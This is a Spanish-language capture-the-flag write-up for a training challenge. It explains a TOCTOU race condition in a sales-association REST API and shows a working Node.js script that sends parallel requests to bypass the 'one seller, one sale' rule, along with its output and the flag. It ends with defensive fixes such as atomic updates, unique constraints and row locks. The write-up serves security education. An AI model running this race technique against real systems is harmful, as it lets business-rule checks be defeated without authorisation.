# Challenge — El Analista (Race Condition TOCTOU → saltar la regla "un vendedor, una venta")

## Consigna

> Sos un analista de ventas y tenés que lograr asociar **todas las ventas a 3 vendedores**, pero el sistema no te lo permite. Utilizá tus habilidades de hacking para hacerlo y superá el desafío.

Hay **4 ventas** y **4 vendedores**. La pantalla ofrece un formulario simple: elegir una venta, elegir un vendedor y apretar **Asociar**. El sistema impone la regla **"un vendedor = una sola venta"**: una vez que un vendedor quedó asociado, no deja volver a usarlo. Con esa regla, 4 ventas necesitarían sí o sí 4 vendedores. El objetivo es meter las 4 ventas en **solo 3**.

---

## Lo que me dieron

- Sitio: `https://chl-<uuid>-el-analista.softwareseguro.com.ar/` (`challenge-id=32`).
- Un panel con **Lista de Ventas** (fecha, monto, "Asociada: No"), **Lista de Vendedores** (nombre, email, "Asociado: No") y el formulario de asociación.

Sin tocar el HTML, abrí **DevTools → Network** y mapeé la API mientras usaba el panel. Es una API REST estilo Django (redirige a rutas con slash final, `APPEND_SLASH`), **abierta** (sin login ni cookies de sesión, `Access-Control-Allow-Origin: *`):

| Método | Ruta | Uso |
|--------|------|-----|
| GET  | `/ventas/`     | `{ventas: [{id, fecha, monto, asociada}]}` — 4 registros |
| GET  | `/vendedores/` | `{vendedores: [{id, nombre, email, asociado}]}` — 4 registros |
| POST | `/asociar/`    | `{"id_venta": N, "id_vendedor": M}` → asocia una venta a un vendedor |

Datos iniciales:

- **Ventas:** 1 ($150.50), 2 ($200.00), 3 ($99.99), 4 ($300.75) — todas `asociada: false`.
- **Vendedores:** 1 Juan Pérez, 2 María García, 3 Carlos López, 4 Ana Martínez — todos `asociado: false`.

Probé el endpoint `/asociar/` a mano para entender su lógica:

```
POST /asociar/  {id_venta:1, id_vendedor:1}
  -> 200 {"message": "Venta asociada al vendedor."}

POST /asociar/  {id_venta:2, id_vendedor:1}   # mismo vendedor, de nuevo
  -> 200 {"message": "Vendedor ya asociado."}  # NO guarda la asociación
```

Ahí está la regla: antes de insertar, el servidor **verifica** si el vendedor ya está asociado y, si lo está, rechaza. En uso secuencial la validación funciona perfecto. El patrón de la lógica es, a grandes rasgos:

```
1. SELECT vendedor WHERE id = id_vendedor
2. IF vendedor.asociado == true  ->  return "Vendedor ya asociado."   # CHECK
3. INSERT asociacion (id_venta, id_vendedor)
4. UPDATE vendedor SET asociado = true                                # USE
```

El detalle fino: entre el **CHECK** (paso 2) y el **USE** (paso 4) hay dos operaciones separadas, **sin transacción atómica ni bloqueo de fila**. Esa ventana es la vulnerabilidad.

---

## ¿Qué es una Race Condition (TOCTOU)?

Una **condición de carrera** aparece cuando el resultado de una operación depende del **orden/tiempo** en que se ejecutan varias tareas concurrentes, y ese orden no está controlado. El caso clásico es **TOCTOU — Time Of Check To Time Of Use** (CWE-367): el programa **comprueba** una condición y **actúa** en base a ella en dos pasos distintos, dando por sentado que nada cambió en el medio.

Acá el servidor comprueba *"¿este vendedor ya está asociado?"* (paso 2) y recién más tarde lo marca como asociado (paso 4). Si llegan **dos requests casi simultáneas** para el **mismo vendedor**, ambas ejecutan el CHECK **antes** de que cualquiera de las dos haya llegado al UPDATE. Las dos "ven" al vendedor libre, las dos pasan la validación y las dos insertan. La regla "un vendedor, una venta" se evapora porque nunca hubo exclusión mutua: entre el chequeo y el uso, el estado quedó al aire.

Es un bug de **concurrencia**, no de input: los datos que mando son perfectamente válidos; lo que exploto es el **tiempo**.

---

## Resolución

El plan para meter 4 ventas en 3 vendedores:

- Venta **1 → vendedor 1** (Juan), normal.
- Ventas **2 y 3 → vendedor 2** (María) **a la vez**, ganando el race → María termina con **dos** ventas.
- Venta **4 → vendedor 3** (Carlos), normal.

Resultado: vendedores 1, 2 y 3 usados (3 en total), vendedor 4 (Ana) sin tocar, y las 4 ventas asociadas.

Como no hay cookies ni auth, lancé el ataque directo contra la API. Usé **Node** (`fetch` nativo) y `Promise.all` para disparar las dos requests del paso 2 en paralelo, que es lo que abre la ventana del race:

```js
// exploit.mjs
const base = "https://chl-<uuid>-el-analista.softwareseguro.com.ar";

const asoc = (id_venta, id_vendedor) =>
  fetch(`${base}/asociar/`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ id_venta, id_vendedor }),
  }).then(async r => ({ st: r.status, body: await r.text(), id_venta, id_vendedor }));

(async () => {
  // Paso 1: Venta 1 -> Juan (vendedor 1)
  console.log(await asoc(1, 1));

  // Paso 2: RACE -> Ventas 2 y 3 al MISMO vendedor 2 (María), en paralelo
  const [a, b] = await Promise.all([asoc(2, 2), asoc(3, 2)]);
  console.log(a, b);

  // Paso 3: Venta 4 -> Carlos (vendedor 3)
  console.log(await asoc(4, 3));
})();
```

> La clave del paso 2 es que las dos requests salgan **en paralelo** (`Promise.all`), no una después de otra. Secuencial, la segunda recibiría `"Vendedor ya asociado."`; en paralelo, ambas pasan el CHECK antes del UPDATE.

Salida de las cuatro requests:

```
[1]  venta=1 vend=1 -> 200 {"message": "Venta asociada al vendedor."}
[2a] venta=2 vend=2 -> 200 {"message": "Venta asociada al vendedor."}
[2b] venta=3 vend=2 -> 200 {"message": "Venta asociada al vendedor."}   <- el race entró
[3]  venta=4 vend=3 -> 200 {"message": "Venta asociada al vendedor."}
```

Las **dos** requests del vendedor 2 devolvieron `"Venta asociada al vendedor."` (y no `"Vendedor ya asociado."`): señal de que ambas ganaron el race y persistieron. Lo confirmé con `GET /ventas/` y `GET /vendedores/`:

```json
VENTAS:     [{"id":1,"asociada":true},{"id":2,"asociada":true},{"id":3,"asociada":true},{"id":4,"asociada":true}]
VENDEDORES: [{"id":1,"asociado":true},{"id":2,"asociado":true},{"id":3,"asociado":true},{"id":4,"asociado":false}]
```

- **4 ventas** asociadas (1, 2, 3, 4).
- **3 vendedores** usados: Juan (1 venta), **María (2 ventas)**, Carlos (1 venta). Ana (4) sin asociar.

### Resultado

Al recargar la página principal, el panel muestra el banner de éxito:

> **¡Felicitaciones! Pasaste el desafío: `db1ab6987f0624b58ae72fa69aba4d14`**

- Las 4 ventas quedaron repartidas en solo 3 vendedores, saltando la regla "un vendedor = una venta".
- Desafío superado ✅

---

## Lo que deja el ejercicio

La raíz es una **Race Condition TOCTOU (CWE-367)**: el servidor hace *check* ("¿vendedor libre?") y *use* (insertar + marcar ocupado) en dos pasos separados, sin atomicidad ni bloqueo. Dos requests concurrentes para el mismo vendedor pasan el check antes de que ninguna aplique el use, y ambas escriben. La validación "un vendedor, una venta" existía, pero **no era atómica**, y una validación no atómica bajo concurrencia es como si no existiera.

Las defensas, de más simple a más robusta:

- **UPDATE atómico condicional (compare-and-swap en la base):** en vez de "leer, decidir, escribir", hacer todo en una sola sentencia:
  `UPDATE vendedor SET asociado = true WHERE id = @id AND asociado = false`.
  Si afectó **0 filas**, el vendedor ya estaba ocupado → rechazar. El motor serializa la escritura de la fila, así que solo una request gana.
- **Constraint único en la base:** si el modelo es "un vendedor, una venta", un `UNIQUE(id_vendedor)` sobre la tabla de asociaciones hace que el segundo INSERT concurrente viole la restricción y falle. La base es la última línea de defensa y la única confiable bajo concurrencia.
- **Transacción con bloqueo de fila:** `SELECT ... FOR UPDATE` (o `UPDLOCK, ROWLOCK` en SQL Server) sobre la fila del vendedor durante toda la operación, para que la segunda request espere a que la primera termine.
- **Concurrencia optimista con `RowVersion` / `[Timestamp]` (EF Core):** la segunda transacción lanza `DbUpdateConcurrencyException` al guardar sobre una versión ya cambiada.
- **En entornos multi-instancia**, un `lock` en memoria del proceso **no alcanza** (cada réplica tiene el suyo): la exclusión mutua tiene que vivir en la base o en un lock distribuido (Redis `SET NX`, `sp_getapplock`).

La lección del módulo: **validar no es suficiente si la validación y la acción no son una sola operación atómica.** Entre el "chequeo" y el "uso", el mundo puede cambiar — y un atacante que controla el *timing* se mete justo en esa grieta.
